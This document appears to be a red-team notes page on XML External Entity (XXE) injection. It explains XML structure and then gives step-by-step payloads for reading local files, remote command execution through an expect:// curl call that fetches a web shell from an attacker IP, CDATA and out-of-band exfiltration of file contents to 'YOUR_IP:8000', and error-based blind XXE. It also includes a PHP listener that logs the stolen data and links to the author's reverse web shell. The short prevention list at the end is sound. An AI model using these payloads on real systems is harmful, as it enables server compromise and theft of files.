### What is It:
A server side vulnerability where the application parses unsafe XML data inside a Document Type Definition (DTD) that resolves references to external entities. These entities, which can be local files or even remote payloads, are imported into the local XML instance and executed upon. DTDs are a set of rules that define the legal building blocks, structure, allowed elements, and attributes for an XML document. DTDs are referenced by applications during runtime to handle the parsing, generation, and handling of XML data. 
#### XML elements:

| Key         | Definition                                                               | Example                                  |
| ----------- | ------------------------------------------------------------------------ | ---------------------------------------- |
| Tag         | Keys of an XML document, wrapped in angle brackets `<>`                  | `<date>`                                 |
| Entity      | XML variables, wrapped with (`&`/`;`) charactes                          | `&lt;`                                   |
| Element     | Basic data unit of XML, defined between a start and close tag            | `<title>Head<title>`                     |
| Attribute   | Optional specifications for elements that are stored in the element tags | `version="1.0"`                          |
| Declaration | First line of an XML document that defines the XML version and encoding  | `<?xml version="1.0" encoding="UTF-8"?>` |

### How to Find It
You can find XXE by injecting a DTD block of XML just after the document declaration that introduces a new parameter and referencing it in a user controlled element later. If the parameter is evaluated dynamically by the application that confirms XXE.
#### Example

```XML
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE <!--Existing_name_of_parameter_you_control--> [
  <!ENTITY <!--Fake_parameter_you_want--> "<!--Test_value-->">
]>
<root>
  <name>
    First
  </name>
  <tel>
  </tel>
  <email>
    &<!--Fake_parameter_name-->;
  </email>
  <message>
    Test
  </message>
</root>
```

Recap of finding steps:
1. Inject the below DTD block just below the document declaration:
```XML
<!DOCTYPE <!--Existing_name_of_parameter_you_control--> [
  <!ENTITY <!--Fake_parameter_you_want--> "<!--Test_value-->">
]>
```
2. Find the corresponding parameter you control in the existing XML and replace the value with the payload:
```XML
&<!--Fake_parameter_name-->;
```
3. Send the modified XML data request and observe the response, if the response echoes you test value if it confirmed
### How to Exploit it:
You can use XXE to read local files and execute commands on the local server.
#### Reading Local Files:
1. Inject the below DTD block just below the document declaration:
```XML
<!DOCTYPE <!--Existing_name_of_parameter_you_control--> [
  <!ENTITY <!--Fake_parameter_you_want--> SYSTEM "php://filter/convert.base64-encode/resource=FILENAME">
]>
```
2. Find the corresponding parameter you control in the existing XML and replace the value with the payload:
```XML
&<!--Fake_parameter_name-->;
```
3. Send the modified XML data request and observe the response, if you get a long base64-encoded value it worked

#### Executing Remote Commands:
1. Inject the below DTD block just below the document declaration:
```XML
<!DOCTYPE <!--Existing_name_of_parameter_you_control--> [
  <!ENTITY <!--Fake_parameter_you_want--> SYSTEM "expect://curl$IFS-O$IFS'OUR_IP/shell.php'">
]>
```
2. Find the corresponding parameter you control in the existing XML and replace the value with the payload:
```XML
&<!--Fake_parameter_name-->;
```
3. Send the modified XML data request and observe the response, if you get an inbound HTTP request on port 80 for a web shell called `shell.php` it will upload and allow you to start interacting with the backend server, just make sure to have both a python HTTP server and netcat listener running before sending the modified XML

P.S. You can use my web shell here for this to be easy: https://github.com/Benjamin-Spoolstra/Red-Teaming-Resources/blob/main/Reverse%20Web%20Shell.md

#### CDATA Exfiltration
1. Create a file called `xxe.dtd` with the below contents:
```XML
<!ENTITY joined "%begin;%file;%end;">
```
2. Start a python http server on port 8000
3. Send the below XXE payload:
```XML
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA[">
  <!ENTITY % file SYSTEM "file:///var/www/html/FILENAME">
  <!ENTITY % end "]]>">
  <!ENTITY % xxe SYSTEM "http://YOUR_IP:8000/xxe.dtd">
  %xxe;
]>
<root>
  <email>&joined;</email>
</root>
```
4. Monitor the listener for the inbound connection

#### Blind XXE via OOB Exfiltration
1. Create a file called `xxe.dtd` with the below contents:
```XML
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=FILENAME">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://YOUR_IP:8000/?content=%file;'>">
```
2. Create a second file called `index.php` with the below contents:
```php
<?php
if(isset($_GET['content'])){
    error_log("\n\n" . base64_decode($_GET['content']));
}
?>
```
3. Start a php listener on port 8000
```bash
php -S 0.0.0.0:8000
```
4. Send the below XXE payload:
```XML
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://YOUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>&content;</root>
```
5. Check the listener for an inbound request with base64-encoded data

#### Error-Based Blind XXE
1. Create a file called `xxe.dtd` with the below contents:
```XML
<!ENTITY % file SYSTEM "file:///path/to/file">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
```
2. Start a python http server on port 8000
3. Send the below XXE payload:
```XML
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://YOUR_IP:8000/xxe.dtd">
  %remote;
  %error;
]>
<root>
  <email>&content;</email>
</root>
```
4. Check the app response for the file contents included in the error message

### How to Prevent It:
There are several ways to mitigate XXE vulnerabilities:
1. Update any XML libraries used by backend programming frameworks
2. Implement secure XML configurations such as disabling references to custom DTDs, disable references to external entities, disable parameter entity processing, disabling support for XInclude, and preventing entity reference loops
3. Implement proper exception handling to avoid displaying runtime errors in web applications
4. Implement a WAF to block XXE payloads